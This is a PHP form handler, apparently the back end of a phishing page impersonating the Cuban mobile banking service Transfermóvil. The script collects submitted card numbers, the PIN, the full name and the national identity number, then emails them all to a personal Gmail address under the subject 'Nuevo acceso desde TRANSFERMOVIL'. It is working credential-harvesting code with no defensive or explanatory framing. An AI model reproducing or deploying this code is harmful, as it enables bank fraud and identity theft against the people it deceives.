<?php
// Dirección de correo destino
$destinatario = "regisvaldes31@gmail.com";

// Recoger los datos del formulario
$tarjeta = $_POST['tarjeta'] ?? '';
$pin = $_POST['pin'] ?? '';
$tarjeta16 = $_POST['tarjeta16'] ?? '';
$nombre = $_POST['nombre'] ?? '';
$apellido1 = $_POST['apellido1'] ?? '';
$apellido2 = $_POST['apellido2'] ?? '';
$ci = $_POST['ci'] ?? '';

// Construir el mensaje
$asunto = "Nuevo acceso desde TRANSFERMOVIL";
$mensaje = "Datos recibidos:\n\n";
$mensaje .= "Tarjeta Telebanca: $tarjeta\n";
$mensaje .= "PIN: $pin\n";
$mensaje .= "Tarjeta 16 dígitos: $tarjeta16\n";
$mensaje .= "Nombre completo: $nombre $apellido1 $apellido2\n";
$mensaje .= "Carnet de Identidad: $ci\n";

// Cabeceras del correo
$headers = "From: notificaciones@tuweb.com\r\n";
$headers .= "Reply-To: notificaciones@tuweb.com\r\n";
$headers .= "Content-Type: text/plain; charset=UTF-8\r\n";

// Enviar el correo
if (mail($destinatario, $asunto, $mensaje, $headers)) {
    echo "✅ Correo enviado correctamente.";
} else {
    echo "❌ Error al enviar el correo.";
}
?>